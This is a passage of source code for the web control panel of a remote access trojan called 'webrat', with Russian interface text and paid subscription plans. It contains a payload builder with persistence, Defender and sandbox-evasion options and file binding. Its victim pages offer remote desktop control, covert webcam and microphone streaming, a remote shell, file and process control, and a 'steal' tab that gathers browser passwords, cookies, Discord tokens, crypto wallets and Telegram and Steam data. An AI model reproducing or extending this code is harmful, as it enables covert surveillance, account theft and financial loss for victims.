  try { history.replaceState(null, '', '#' + key); } catch {}
}

for (const n of navItems) {
  n.onclick = (e) => {
    e.preventDefault();
    show(n.dataset.tab);
  };
}

const clean = (s) => String(s).replace(/[&<>"]/g, (c) => ({ '&': '&amp;', '<': '&lt;', '>': '&gt;', '"': '&quot;' }[c]));

const hook = document.getElementById('hook');
const hookFld = document.getElementById('hook-fld');
const hookTg = document.getElementById('hook-tg');

function syncHook() {
  hookFld.classList.toggle('off', !hook.checked);
  hookTg.classList.toggle('off', !hook.checked);
}
hook.onchange = syncHook;

let icon = '';
const ico = document.getElementById('ico');
const icoFile = document.getElementById('ico-file');
const icoName = document.getElementById('ico-name');

ico.onchange = () => {
  if (ico.checked) icoFile.click();
  else { icon = ''; icoFile.value = ''; icoName.textContent = 'файл не выбран'; save(); }
};

icoFile.onchange = () => {
  const f = icoFile.files[0];
  if (!f) { ico.checked = false; return; }
  if (!/\.ico$/i.test(f.name)) {
    ico.checked = false;
    icoName.textContent = 'нужен файл .ico';
    return;
  }
  const r = new FileReader();
  r.onload = () => {
    icon = String(r.result).split(',')[1] || '';
    icoName.textContent = f.name + ' · ' + Math.round(f.size / 1024) + ' кб';
    save();
  };
  r.readAsDataURL(f);
};

const jf = document.getElementById('join-file');
const jn = document.getElementById('join-name');
const upProg = document.getElementById('up-prog');
const upFill = upProg.firstElementChild;
let joinWant = false;

function upPct(on, pct) {
  upProg.classList.toggle('on', !!on);
  upFill.style.width = on ? Math.max(3, Math.min(100, pct)) + '%' : '0';
}

jn.onclick = () => { if (!go.disabled) jf.click(); };

jf.onchange = () => {
  const f = jf.files[0];
  jn.textContent = f
    ? f.name + ' · ' + (f.size / 1048576).toFixed(2) + ' мб · нажми build + join'
    : 'файл не выбран';
  if (f && joinWant) { joinWant = false; build(true); }
  else joinWant = false;
};

const UP_CHUNK = 2 << 20;
const UP_CHUNK_MIN = 256 << 10;
const UP_TRIES = 4;

async function upCall(name, state, token, offset, body, size) {
  const h = { 'x-state': state };
  if (token) h['x-token'] = token;
  if (offset != null) h['x-offset'] = String(offset);
  if (size != null) h['x-size'] = String(size);
  const r = await fetch('/api/build/payload?name=' + encodeURIComponent(name), { method: 'POST', headers: h, body });
  const j = await r.json().catch(() => null);
  return { ok: !!(r.ok && j && j.ok), j };
}

// файл уходит кусками: сервер режет тело — кусок уменьшается вдвое и кусок
// повторяется с тем же смещением, поэтому дублей и потерь нет
async function uploadJoin(f) {
  if (!f.size) throw new Error('файл пустой');
  const begin = await upCall(f.name, 'begin', '', null, null, f.size);
  if (!begin.ok || !begin.j || !begin.j.token) throw new Error((begin.j && begin.j.error) || 'сервер не принял загрузку');
  const token = begin.j.token;

  try {
    let chunk = UP_CHUNK;
    let off = 0;
    let tries = 0;
    const started = Date.now();

    while (off < f.size) {
      const size = Math.min(chunk, f.size - off);
      const r = await upCall(f.name, 'part', token, off, f.slice(off, off + size));

      if (r.ok) {
        off += size;
        tries = 0;
        const el = (Date.now() - started) / 1000;
        const sp = el > 0.4 ? off / el : 0;
        out.innerHTML = 'статус: <b>загрузка файла</b><br>' + clean(f.name) + ' · ' +
          (off / 1048576).toFixed(1) + ' / ' + (f.size / 1048576).toFixed(1) + ' мб' +
          (sp > 0 ? ' · ' + (sp / 1048576).toFixed(1) + ' мб/с' : '');
        upPct(true, (off / f.size) * 100);
        continue;
      }

      if (chunk > UP_CHUNK_MIN) {
        chunk = Math.max(UP_CHUNK_MIN, chunk / 2);
        tries = 0;
        continue;
      }
      if (++tries < UP_TRIES) {
        await new Promise((res) => setTimeout(res, 700 * tries));
        continue;
      }
      throw new Error((r.j && r.j.error) || ('обрыв на ' + (off / 1048576).toFixed(1) + ' мб'));
    }

    const end = await upCall(f.name, 'end', token, null, null);
    if (!end.ok) throw new Error((end.j && end.j.error) || 'сервер не принял файл целиком');
    return token;
  } catch (e) {
    await upCall(f.name, 'error', token, null, null).catch(() => {});
    throw e;
  }
}

const KEY = 'webrat.builder';
const BOOLS = ['admin', 'startup', 'run', 'schtask', 'wd', 'hook', 'conn', 'newconn', 'shot', 'sys', 'copy', 'ico', 'vm', 'autosteal'];
const TEXTS = ['name', 'tag', 'webhook', 'taskname', 'wdname', 'copyname'];
const SELECTS = ['copydir', 'pack'];

function save() {
  try {
    const o = { icon };
    for (const id of BOOLS) o[id] = document.getElementById(id).checked;
    for (const id of TEXTS) o[id] = document.getElementById(id).value;
    for (const id of SELECTS) o[id] = document.getElementById(id).value;
    localStorage.setItem(KEY, JSON.stringify(o));
  } catch {}
}

function load() {
  let o = null;
  try { o = JSON.parse(localStorage.getItem(KEY) || 'null'); } catch {}
  if (!o) return;
  for (const id of BOOLS) if (typeof o[id] === 'boolean') document.getElementById(id).checked = o[id];
  for (const id of TEXTS) if (typeof o[id] === 'string') document.getElementById(id).value = o[id];
  for (const id of SELECTS) {
    const el = document.getElementById(id);
    if (typeof o[id] === 'string' && [...el.options].some((x) => x.value === o[id])) el.value = o[id];
  }
  if (o.icon) { icon = o.icon; icoName.textContent = 'иконка выбрана'; }
}

document.addEventListener('input', save);
document.addEventListener('change', save);

load();
document.getElementById('vm').checked = true;
syncHook();

const out = document.getElementById('out');
const go = document.getElementById('go');
const gojoin = document.getElementById('gojoin');

function saveBlob(blob, name) {
  const a = document.createElement('a');
  const u = URL.createObjectURL(blob);
  a.href = u;
  a.download = name;
  document.body.appendChild(a);
  a.click();
  a.remove();
  setTimeout(() => URL.revokeObjectURL(u), 10000);
}

function payload() {
  return {
    name: document.getElementById('name').value,
    tag: document.getElementById('tag').value,
    admin: document.getElementById('admin').checked,
    startup: document.getElementById('startup').checked,
    run: document.getElementById('run').checked,
    schtask: document.getElementById('schtask').checked,
    taskname: document.getElementById('taskname').value,
    wd: document.getElementById('wd').checked,
    wdname: document.getElementById('wdname').value,
    hook: hook.checked,
    webhook: document.getElementById('webhook').value,
    conn: document.getElementById('conn').checked,
    newconn: document.getElementById('newconn').checked,
    shot: document.getElementById('shot').checked,
    sys: document.getElementById('sys').checked,
    copy: document.getElementById('copy').checked,
    copydir: document.getElementById('copydir').value,
    copyname: document.getElementById('copyname').value,
    vm: document.getElementById('vm').checked,
    autosteal: document.getElementById('autosteal').checked,
    pack: document.getElementById('pack').value,
    icon,
    dl: true
  };
}

function lock(on) {
  go.disabled = on;
  gojoin.disabled = on;
}

async function build(join) {
  if (go.disabled) return;
  const body = payload();
  body.join = !!join;

  if (join) {
    const f = jf.files[0];
    if (!f) {
      out.innerHTML = 'статус: <b>ошибка</b><br>сначала выбери файл для склейки';
      return;
    }
    lock(true);
    out.innerHTML = 'статус: <b>загрузка файла</b><br>' + clean(f.name) + ' · 0.0 / ' + (f.size / 1048576).toFixed(1) + ' мб';
    try {
      body.joinToken = await uploadJoin(f);
    } catch (e) {
      upPct(false);
      out.innerHTML = 'статус: <b>ошибка</b><br>' + clean(String(e.message || e));
      lock(false);
      return;
    }
    upPct(false);
  }

  lock(true);
  out.innerHTML = 'статус: <b>компиляция…</b><br>' + (body.join ? 'сборка и склейка, ' : '') + 'это занимает до минуты';

  try {
    const r = await fetch('/api/build', {
      method: 'POST',
      headers: { 'content-type': 'application/json' },
      body: JSON.stringify(body)
    });
    if (!r.ok) {
      const j = await r.json().catch(() => ({}));
      out.innerHTML = 'статус: <b>ошибка</b><br>' + clean(j.error || r.status);
      lock(false);
      return;
    }
    const blob = await r.blob();
    const cd = r.headers.get('x-file');
    const nm = cd ? decodeURIComponent(cd) : 'build.exe';
    saveBlob(blob, nm);
    out.innerHTML = 'статус: <b>готово</b><br>файл: ' + clean(nm) + '<br>размер: ' + (blob.size / 1048576).toFixed(2) + ' мб<br>скачивание началось само';
  } catch {
    out.innerHTML = 'статус: <b>ошибка</b><br>сеть недоступна';
  }
  lock(false);
}

go.onclick = () => { joinWant = false; build(false); };
gojoin.onclick = () => {
  if (go.disabled) return;
  if (!jf.files[0]) { joinWant = true; jf.click(); return; }
  build(true);
};

show(location.hash.slice(1) || ${JSON.stringify(tab)});
</script></body></html>`;
}

function usersPage(user, list, err = '') {
  const rows = list.map((u) => `<tr class="row">
<td>${esc(u.login)}</td><td>${esc(u.role)}</td><td>${u.premium ? `${esc(u.plan || '—')}<br><span class="out">осталось ${fmtLeft(u.premiumUntil)}</span>` : 'нет'}</td>
<td>${new Date(u.createdAt).toLocaleDateString()}</td>
<td class="ua">${u.id === user.id ? '<span class="out">это ты</span>' : `
<form method="post" action="/api/users/role"><input type="hidden" name="id" value="${esc(u.id)}">
<input type="hidden" name="role" value="${u.role === 'admin' ? 'user' : 'admin'}">
<button class="btn">${u.role === 'admin' ? 'разжаловать' : 'сделать админом'}</button></form>
<form method="post" action="/api/users/premium"><input type="hidden" name="id" value="${esc(u.id)}">
<select name="plan" style="width:auto">
  <option value="" ${!u.premium ? 'selected' : ''}>без подписки</option>
  <option value="start" ${u.plan === 'start' ? 'selected' : ''}>start</option>
  <option value="pro" ${u.plan === 'pro' ? 'selected' : ''}>pro</option>
</select>
<input name="days" type="number" value="30" min="1" max="3650" style="width:64px">
<button class="btn">выдать</button></form>
<form method="post" action="/api/users/password"><input type="hidden" name="id" value="${esc(u.id)}">
<input name="password" placeholder="новый пароль" minlength="4" required>
<button class="btn">сменить пароль</button></form>
<form method="post" action="/api/users/delete"><input type="hidden" name="id" value="${esc(u.id)}">
<button class="btn" onclick="return confirm('Удалить ${esc(u.login)}?')">удалить</button></form>`}</td></tr>`).join('');

  return head('пользователи', user.accent, user.snow !== false) + `<body><div class="app">${sidebar(user, 'users')}<main>
<header class="top"><span class="pill">аккаунтов: ${list.length}</span></header>
<div class="content">
<div class="bar"><h2>пользователи</h2></div>
<div class="out" style="margin-bottom:12px">один аккаунт = одна сессия, на двоих расшарить не выйдет</div>
${err ? `<div class="err" style="margin-bottom:12px">${esc(err)}</div>` : ''}
<div class="card" style="max-width:560px;margin-bottom:16px">
  <h3>создать пользователя</h3>
  <form method="post" action="/api/users/create" style="display:flex;gap:8px;flex-wrap:wrap;align-items:center">
    <input name="login" placeholder="логин" minlength="3" maxlength="32" required>
    <input name="password" type="password" placeholder="пароль (от 4)" minlength="4" required>
    <select name="role" style="width:auto">
      <option value="user">обычный</option>
      <option value="admin">админ</option>
    </select>
    <select name="plan" style="width:auto">
      <option value="">без подписки</option>
      <option value="start">start</option>
      <option value="pro">pro</option>
    </select>
    <input name="days" type="number" value="30" min="1" max="3650" style="width:64px">
    <button class="btn pri">создать</button>
  </form>
</div>
<table><thead><tr><th>логин</th><th>роль</th><th>подписка</th><th>создан</th><th>действия</th></tr></thead>
<tbody>${rows}</tbody></table>
<div class="out" style="margin-top:12px">свой пароль и удаление своего аккаунта — в <a href="/app/settings">настройках</a></div>
</div></main></div>${user.snow !== false ? SNOW : ''}</body></html>`;
}

function settingsPage(user, accent, snow, error, ok, tab) {
  const pane = (key, inner) =>
    `<div class="tab-pane" data-pane="${key}"${tab === key ? '' : ' hidden'}>${inner}</div>`;

  const nav = (key, label) =>
    `<a class="nav-item${tab === key ? ' active' : ''}" href="#${key}" data-tab="${key}">${label}</a>`;

  const sub = `<div class="card" style="max-width:420px">
  <h3>подписка</h3>
  <div class="out">статус: <b>${user.premium ? 'активна' : 'нет'}</b></div>
  ${user.premium && user.premiumUntil ? `<div class="out">тариф: <b>${esc(user.plan || '—')}</b>, осталось <b class="left" data-until="${user.premiumUntil}">${fmtLeft(user.premiumUntil)}</b></div><div class="out">до ${fmtDate(user.premiumUntil)}</div>` : ''}
  ${error ? `<div class="err" style="margin-top:10px">${esc(error)}</div>` : ''}
  ${ok ? `<div class="ok" style="margin-top:10px">${esc(ok)}</div>` : ''}
  <a class="btn pri wide" href="/app/shop" style="margin:12px 0">продлить / купить</a>
  <a class="btn wide" href="${DA_URL}" target="_blank" rel="noopener" style="margin-bottom:12px">задонатить через donation alerts</a>
  <form method="post" action="/api/pay/check" style="margin-bottom:12px">
    <button class="btn wide">проверить оплату</button>
  </form>
  <form method="post" action="/api/activate">
    <input type="hidden" name="tab" value="${tab}">
    <label class="fld"><span>ключ активации</span><input name="key" placeholder="xxxx" autocomplete="off"></label>
    <button class="btn pri wide">активировать</button>
  </form>
</div>`;

  const design = `<div class="card" style="max-width:420px">
  <h3>акцентный цвет</h3>
  <form method="post" action="/api/accent">
    <input type="hidden" name="tab" value="${tab}">
    <label class="fld"><span>цвет</span><input type="color" name="color" value="${esc(accent)}"></label>
    <button class="btn pri wide">применить</button>
  </form>
  <h3 style="margin-top:18px">снежинки</h3>
  <div class="out">сейчас: <b>${snow ? 'включены' : 'выключены'}</b></div>
  <form method="post" action="/api/snow" style="margin-top:10px">
    <input type="hidden" name="tab" value="${tab}">
    <button class="btn wide">${snow ? 'выключить' : 'включить'}</button>
  </form>
</div>`;

  const pass = `<div class="card" style="max-width:420px">
  <h3>смена пароля</h3>
  <form method="post" action="/api/password">
    <input type="hidden" name="tab" value="${tab}">
    <label class="fld"><span>текущий пароль</span><input type="password" name="current" required autocomplete="current-password"></label>
    <label class="fld"><span>новый пароль</span><input type="password" name="next" required minlength="4" autocomplete="new-password"></label>
    <button class="btn pri wide">сменить</button>
  </form>
</div>`;

  const del = `<div class="card" style="max-width:420px">
  <h3>удалить аккаунт</h3>
  <div class="out">клиенты перевесятся на другого админа, аккаунт не восстановить</div>
  <form method="post" action="/api/account/delete" style="margin-top:12px"
        onsubmit="return confirm('Удалить аккаунт?')">
    <input type="hidden" name="tab" value="${tab}">
    <label class="fld"><span>пароль для подтверждения</span><input type="password" name="password" required autocomplete="current-password"></label>
    <button class="btn wide">удалить аккаунт</button>
  </form>
</div>`;

  const sess = `<div class="card" style="max-width:420px">
  <h3>${esc(user.login)}</h3>
  <div class="out">роль: <b>${esc(user.role || 'user')}</b></div>
  <div class="out">сессия: <b>это устройство</b>, второе подключение выбивает первое</div>
  <form method="post" action="/api/logout" style="margin-top:12px">
    <button class="btn wide">выйти из аккаунта</button>
  </form>
</div>`;

  return head('настройки', accent, snow) + `<body><div class="app"><aside><div class="logo">настройки<span>аккаунт</span></div><nav>
<a class="nav-item back" href="/app"><span class="arrow">←</span>back</a>
${nav('sub', 'подписка')}
${nav('design', 'оформление')}
${nav('pass', 'пароль')}
${nav('del', 'удаление')}
${nav('sess', 'сессия')}
</nav><div class="side-foot">${esc(user.login)}<br>${esc(user.role || 'user')}</div></aside><main>
<header class="top"><span class="pill">аккаунт</span></header>
<div class="content">
${pane('sub', sub)}
${pane('design', design)}
${pane('pass', pass)}
${pane('del', del)}
${pane('sess', sess)}
</div></main></div>${snow ? SNOW : ''}
<script>
${LEFT_TICK.replace(/<\/?script>/g, '')}
const navItems = [...document.querySelectorAll('.nav-item[data-tab]')];
const panes = [...document.querySelectorAll('.tab-pane')];
for (const n of navItems) {
  n.onclick = (e) => {
    e.preventDefault();
    for (const p of panes) p.hidden = p.dataset.pane !== n.dataset.tab;
    for (const x of navItems) x.classList.toggle('active', x === n);
    for (const f of document.querySelectorAll('input[name=tab]')) f.value = n.dataset.tab;
    try { history.replaceState(null, '', '#' + n.dataset.tab); } catch {}
  };
}
const h = location.hash.slice(1);
if (h) {
  const t = navItems.find((n) => n.dataset.tab === h);
  if (t) t.click();
}
</script></body></html>`;
}

const CAT = [
  [['exe', 'msi', 'bat', 'cmd', 'com', 'scr', 'ps1', 'sh', 'vbs'], '#4da3ff', 'EXE'],
  [['zip', 'rar', '7z', 'tar', 'gz', 'bz2', 'xz', 'iso', 'cab'], '#c084fc', 'ZIP'],
  [['png', 'jpg', 'jpeg', 'gif', 'bmp', 'webp', 'svg', 'ico', 'tif', 'tiff', 'psd'], '#4ade80', 'IMG'],
  [['mp4', 'mkv', 'avi', 'mov', 'wmv', 'webm', 'flv', 'mpg', 'mpeg', 'm4v'], '#f472b6', 'VID'],
  [['mp3', 'wav', 'flac', 'ogg', 'm4a', 'aac', 'wma', 'opus'], '#fb923c', 'SND'],
  [['js', 'ts', 'jsx', 'tsx', 'json', 'html', 'css', 'scss', 'go', 'py', 'c', 'cpp', 'h', 'hpp', 'java', 'php', 'rs', 'cs', 'sql', 'xml', 'yml', 'yaml', 'toml'], '#38bdf8', 'SRC'],
  [['pdf'], '#ef4444', 'PDF'],
  [['doc', 'docx', 'rtf', 'odt', 'pages'], '#60a5fa', 'DOC'],
  [['xls', 'xlsx', 'csv', 'ods'], '#34d399', 'XLS'],
  [['ppt', 'pptx', 'odp'], '#fb7185', 'PPT'],
  [['txt', 'log', 'md', 'ini', 'cfg', 'conf', 'reg', 'env'], '#94a3b8', 'TXT'],
  [['dll', 'sys', 'ocx', 'drv', 'lib', 'so'], '#8b98a6', 'DLL']
];

function clientPage(user, c, tab) {
  const rd = `<div class="rd-bar">
<button class="btn pri" id="play">старт</button>
<label class="sw" style="margin:0"><input type="checkbox" id="mouse"><span class="sw-i"></span><span class="sw-l">mouse</span></label>
<span class="pill" id="fps">0 fps</span></div>
<div class="rd" id="stage"><img class="shot" id="scr" alt="" style="display:none">
<div class="rd-ph" id="ph">нажми «старт»<br><span>${esc(c.os)} · ${esc(c.ip)}</span></div></div>
<input id="keys" class="search off" style="width:100%;margin-top:10px" readonly placeholder="включи mouse — клик, перетаскивание и клавиатура">`;

  const cam = `<div class="rd-bar">
<select id="cdev"><option value="">поиск устройств…</option></select>
<button class="btn pri" id="cplay">старт</button>
<span class="pill" id="cfps">0 fps</span></div>
<div class="rd" id="cstage"><img class="shot" id="cscr" alt="" style="display:none;cursor:default">
<div class="rd-ph" id="cph">веб-камера<br><span>ffmpeg скачается автоматически</span></div></div>`;

  const mic = `<div class="rd-bar">
<select id="mdev"><option value="">поиск устройств…</option></select>
<button class="btn pri" id="mplay">слушать</button>
<span class="pill" id="mstate">выкл</span></div>
<div class="meter"><i id="mlevel"></i></div>
<div class="out" style="margin-top:12px">непрерывный поток s16le 16 кГц, джиттер-буфер 0.25 с, куски склеиваются в общий таймлайн без пауз</div>`;

  const fm = `<div class="fm-path"><button class="btn" id="up">↑</button><input id="path" value="C:\\\\Users" placeholder="C:\\\\"><button class="btn" id="go">перейти</button></div>
<div id="list" class="fm-list">загрузка…</div>
<div id="menu" class="ctx" hidden></div>
<input id="file" type="file" multiple hidden>`;

  const proc = `<div class="pr-bar"><input id="pq" class="search" placeholder="фильтр по имени или pid">
<button class="btn" id="prf">обновить</button><span class="pill" id="prc">0</span></div>
<div id="plist" class="pr-list">загрузка…</div>
<div id="pmenu" class="ctx" hidden></div>`;

  const sh = `<div class="sh" id="out">готов</div>
<div class="sh-in"><input id="cmd" placeholder="whoami"><button class="btn pri" id="run">выполнить</button></div>`;

  const steal = `<div class="warn">архив уходит на сервер частями по 2 мб, куски при обрыве повторяются, объём сбора ограничен. пароли браузеров, куки, токены дискорда, кошельки, telegram, steam, wi-fi и system info собираются в один zip.</div>
<div class="tk-bar">
<button class="btn pri" id="sgo">steal</button>
<button class="btn" id="sstop" disabled>стоп</button>
<button class="btn" id="sref">обновить</button>
<a class="btn pri" id="sdl" download hidden>скачать zip</a>
<span class="tk-sp"></span>
<span class="pill" id="sstate">нет данных</span>
</div>
<div class="tk-prog" id="sprog"><i></i></div>
<div class="sk-log" id="sout">нажми steal — соберёт пароли браузеров, куки, токены дискорда, кошельки, telegram, steam, wi-fi и систему в zip</div>
<div class="out" style="margin-top:10px">архив лежит на сервере и удаляется сразу после скачивания</div>`;

  const fun = `<div class="fun-grid">
<div class="card">
  <h3>запустить файл</h3>
  <input type="file" id="xfile" hidden>
  <button class="btn wide" id="xbrowse">обзор</button>
  <button class="btn pri wide" id="xgo">загрузить и запустить</button>
  <div class="out" id="xout">файл не выбран</div>
</div>
<div class="card">
  <h3>обои</h3>
  <label class="fld"><span>картинка (png / jpg)</span><input type="file" id="wfile" accept="image/png,image/jpeg"></label>
  <button class="btn pri wide" id="wgo">поставить на рабочий стол</button>
  <div class="out" id="wout">файл не выбран</div>
</div>
<div class="card">
  <h3>открыть ссылку</h3>
  <label class="fld"><span>адрес</span><input id="uurl" placeholder="https://…" spellcheck="false"></label>
  <button class="btn wide" id="ugo">открыть в браузере</button>
  <div class="out" id="uout">ждёт отправки</div>
</div>
<div class="card">
  <h3>фейк ошибки</h3>
  <label class="fld"><span>текст окна</span><textarea id="mtext" rows="3" placeholder="не удалось загрузить модуль ядра"></textarea></label>
  <div class="fun-2">
    <label class="fld"><span>кнопки</span><select id="mbtn"><option value="ok">ok</option><option value="okcancel">ok / cancel</option><option value="yesno">да / нет</option><option value="yesnocancel">да / нет / отмена</option><option value="retrycancel">повтор / отмена</option></select></label>
    <label class="fld"><span>иконка</span><select id="mico"><option value="error">ошибка</option><option value="warn">внимание</option><option value="info">инфо</option><option value="question">вопрос</option></select></label>
  </div>
  <label class="fld"><span>заголовок</span><input id="mtitle" value="webrat"></label>
  <button class="btn pri wide" id="mgo">показать</button>
  <div class="out" id="mout">ждёт отправки</div>
</div>
<div class="card">
  <h3>громкость</h3>
  <label class="fld"><span>шагов</span><input id="lcount" type="number" value="5" min="1" max="60"></label>
  <div class="fun-2">
    <button class="btn" id="lup">громче</button>
    <button class="btn" id="ldown">тише</button>
  </div>
  <button class="btn wide" id="lmute">mute</button>
</div>
<div class="card">
  <h3>монитор и мышь</h3>
  <button class="btn wide" id="ogoff">выключить монитор</button>
  <button class="btn wide" id="oswap">поменять кнопки мыши</button>
  <button class="btn wide" id="oicons">скрыть / показать иконки</button>
  <div class="out" id="oout">ждёт отправки</div>
</div>
<div class="card">
  <h3>буфер обмена</h3>
  <label class="fld"><span>текст</span><textarea id="ctext" rows="2" placeholder="текст, который окажется в буфере"></textarea></label>
  <button class="btn wide" id="cgo">скопировать</button>
  <div class="out" id="cout">ждёт отправки</div>
</div>
</div>`;

  const body = tab === 'fm' ? fm : tab === 'sh' ? sh : tab === 'steal' ? steal : tab === 'fun' ? fun : tab === 'cam' ? cam : tab === 'mic' ? mic : tab === 'proc' ? proc : rd;

  return head(c.host, user.accent, user.snow !== false) + `<body><div class="app">${clientSidebar(user, c, tab)}<main>
<header class="top">
<span class="pill"><i class="dot ${c.status === 'on' ? 'on' : ''}"></i>${esc(c.host)}</span>
<span class="pill">${esc(c.user)}</span><span class="pill">${esc(c.ip)}</span><span class="pill">${esc(c.tag || '—')}</span>
<span class="pill">${esc(c.owner)}</span>${c.ghost ? '<span class="pill">песочница</span>' : ''}</header>
<div class="content">${body}</div></main></div>${user.premium ? '' : paywall()}${user.snow !== false ? SNOW : ''}
<script>
const ID = ${JSON.stringify(c.id)};
const online = ${c.status === 'on'};
const api = (p) => '/api/clients/' + encodeURIComponent(ID) + p;

async function cmd(type, arg, data) {
  if (!online) return { ok: false, data: 'клиент офлайн' };
  const r = await fetch(api('/cmd'), {
    method: 'POST',
    headers: { 'content-type': 'application/json' },
    body: JSON.stringify({ type, arg, data })
  });
  return r.json().catch(() => ({ ok: false, data: 'ошибка сети' }));
}

async function input(ev) {
  if (!online) return;
  await fetch(api('/input'), {
    method: 'POST',
    headers: { 'content-type': 'application/json' },
    body: JSON.stringify(ev)
  }).catch(() => {});
}

const CAT = ${JSON.stringify(CAT)};

function fmIconJs(name, dir) {
  if (dir) return '<svg viewBox="0 0 16 16" class="fm-svg" style="color:#c8a53c"><path d="M1.4 3.3h4.4l1.4 1.9h7.4v7.6H1.4z" fill="currentColor"/></svg>';
  const i = name.lastIndexOf('.');
  const ext = i > 0 ? name.slice(i + 1).toLowerCase() : '';
  let color = '#7a7a7a', label = ext ? 'FILE' : 'BIN';
  for (const [exts, col, lab] of CAT) if (exts.includes(ext)) { color = col; label = lab; break; }
  return '<svg viewBox="0 0 16 16" class="fm-svg" style="color:' + color + '">'
    + '<rect x="1.6" y="1.2" width="12.8" height="13.6" rx="2" fill="currentColor"/>'
    + '<text x="8" y="11.2" text-anchor="middle" font-size="5.6" font-family="Rubik,sans-serif" font-weight="700" fill="#08090a">' + label + '</text></svg>';
}

const DEF_ICO = 'data:image/svg+xml;utf8,' + encodeURIComponent(
  '<svg xmlns="http://www.w3.org/2000/svg" viewBox="0 0 16 16">' +
  '<rect x="1.6" y="1.2" width="12.8" height="13.6" rx="2" fill="#7f8b96"/>' +
  '<text x="8" y="11.2" text-anchor="middle" font-size="5.6" font-family="sans-serif" font-weight="700" fill="#08090a">EXE</text>' +
  '</svg>'
);
${tab === 'rd' ? `
const scr = document.getElementById('scr');
const ph = document.getElementById('ph');
const fpsEl = document.getElementById('fps');
const playBtn = document.getElementById('play');
const keys = document.getElementById('keys');
const mouseSw = document.getElementById('mouse');
const mo = () => !!mouseSw.checked;
let live = false, statT = null;

function syncMouse() {
  const on = mo();
  keys.classList.toggle('off', !on);
  keys.readOnly = !on;
  scr.style.cursor = on ? 'crosshair' : 'default';
  if (!on) keys.blur();
}
mouseSw.onchange = syncMouse;
syncMouse();

function setLive(on) {
  if (on === live) return;
  live = on;
  playBtn.textContent = on ? 'стоп' : 'старт';
  playBtn.classList.toggle('pri', !on);
  if (on) {
    ph.style.display = 'none';
    scr.style.display = 'block';
    scr.src = api('/mjpeg?t=' + Date.now());
    statT = setInterval(async () => {
      const r = await fetch(api('/stats')).then((x) => x.json()).catch(() => null);
      if (r) fpsEl.textContent = (r.fps || 0) + ' fps';
    }, 1000);
  } else {
    clearInterval(statT);
    scr.removeAttribute('src');
    scr.style.display = 'none';
    ph.style.display = '';
    fpsEl.textContent = '0 fps';
    fetch(api('/stream'), {
      method: 'POST',
      headers: { 'content-type': 'application/json' },
      body: JSON.stringify({ on: false })
    }).catch(() => {});
  }
}

playBtn.onclick = () => setLive(!live);

scr.onerror = () => {
  if (!live) return;
  setTimeout(() => { if (live) scr.src = api('/mjpeg?t=' + Date.now()); }, 600);
};

function pos(e) {
  const r = scr.getBoundingClientRect();
  return { x: (e.clientX - r.left) / r.width, y: (e.clientY - r.top) / r.height };
}

scr.onclick = (e) => {
  if (!mo()) return;
  const p = pos(e);
  input({ type: 'click', x: p.x, y: p.y });
  keys.focus();
};

scr.oncontextmenu = (e) => {
  e.preventDefault();
  if (!mo()) return;
  const p = pos(e);
  input({ type: 'rclick', x: p.x, y: p.y });
};

scr.onmousemove = (e) => {
  if (!mo()) return;
  const p = pos(e);
  input({ type: 'move', x: p.x, y: p.y });
};

scr.onmousedown = (e) => {
  if (!mo() || e.button !== 0) return;
  const p = pos(e);
  input({ type: 'down', x: p.x, y: p.y });
};

scr.onmouseup = (e) => {
  if (!mo() || e.button !== 0) return;
  const p = pos(e);
  input({ type: 'up', x: p.x, y: p.y });
};

keys.onkeydown = (e) => {
  if (!mo()) return;
  e.preventDefault();
  if (e.key.length === 1) input({ type: 'text', text: e.key });
  else input({ type: 'key', key: e.key });
};

window.addEventListener('beforeunload', () => {
  if (live) navigator.sendBeacon(api('/stream'), new Blob([JSON.stringify({ on: false })], { type: 'application/json' }));
});` : ''}
${tab === 'cam' ? `
const cscr = document.getElementById('cscr');
const cph = document.getElementById('cph');
const cfps = document.getElementById('cfps');
const cplay = document.getElementById('cplay');
const cdev = document.getElementById('cdev');
let clive = false, ct = null, cTimer = null;

function cwait(msg) {
  cdev.innerHTML = '<option value="">' + msg + '</option>';
  clearTimeout(cTimer);
  cTimer = setTimeout(fillDevs, 3000);
}

async function fillDevs() {
  clearTimeout(cTimer);
  const j = await cmd('devices', '');
  let list = [], err = '', pending = false;
  try { const o = JSON.parse(j.data); list = o.video || []; err = o.error || ''; pending = !!o.pending; } catch {}
  if (pending) return cwait(err || 'ffmpeg ещё качается, подождите…');
  cdev.innerHTML = '';
  if (!list.length) {
    cdev.innerHTML = '<option value="">' + (err || 'камера не найдена') + '</option>';
    return;
  }
  for (const n of list) {
    const o = document.createElement('option');
    o.value = n;
    o.textContent = n;
    cdev.appendChild(o);
  }
}

async function cset(on) {
  if (on === clive) return;
  clive = on;
  cplay.textContent = on ? 'стоп' : 'старт';
  cplay.classList.toggle('pri', !on);
  if (on) {
    const j = await cmd('cam', '', 'start|' + cdev.value);
    if (!j.ok) {
      clive = false;
      cplay.textContent = 'старт';
      cplay.classList.add('pri');
      cph.style.display = '';
      cph.innerHTML = j.data || 'не удалось';
      if (/подождите|качается/.test(j.data || '')) {
        cwait('ffmpeg ещё качается, подождите…');
        clearTimeout(cTimer);
        cTimer = setTimeout(() => { if (!clive) cset(true); }, 3000);
      }
      return;
    }
    cph.style.display = 'none';
    cscr.style.display = 'block';
    cscr.src = api('/cam?t=' + Date.now());
    ct = setInterval(async () => {
      const r = await fetch(api('/stats')).then((x) => x.json()).catch(() => null);
      if (r) cfps.textContent = (r.camFps || 0) + ' fps';
    }, 1000);
  } else {
    clearInterval(ct);
    cscr.removeAttribute('src');
    cscr.style.display = 'none';
    cph.style.display = '';
    cph.innerHTML = 'веб-камера<br><span>ffmpeg скачается автоматически</span>';
    cfps.textContent = '0 fps';
    cmd('cam', '', 'stop');
  }
}

cplay.onclick = () => cset(!clive);
cscr.onerror = () => { if (clive) setTimeout(() => { if (clive) cscr.src = api('/cam?t=' + Date.now()); }, 700); };
fillDevs();` : ''}
${tab === 'mic' ? `
const mdev = document.getElementById('mdev');
const mplay = document.getElementById('mplay');
const mstate = document.getElementById('mstate');
const mlevel = document.getElementById('mlevel');
const RATE = 16000;
const TARGET = 0.25;
const MAXAHEAD = 1.0;
let mlive = false, actx = null, aborted = null, nextTime = 0, mTimer = null;
const playing = new Set();

function mwait(msg) {
  mdev.innerHTML = '<option value="">' + msg + '</option>';
  clearTimeout(mTimer);
  mTimer = setTimeout(mfill, 3000);
}

async function mfill() {
  clearTimeout(mTimer);
  const j = await cmd('devices', '');
  let list = [], err = '', pending = false;
  try { const o = JSON.parse(j.data); list = o.audio || []; err = o.error || ''; pending = !!o.pending; } catch {}
  if (pending) return mwait(err || 'ffmpeg ещё качается, подождите…');
  mdev.innerHTML = '';
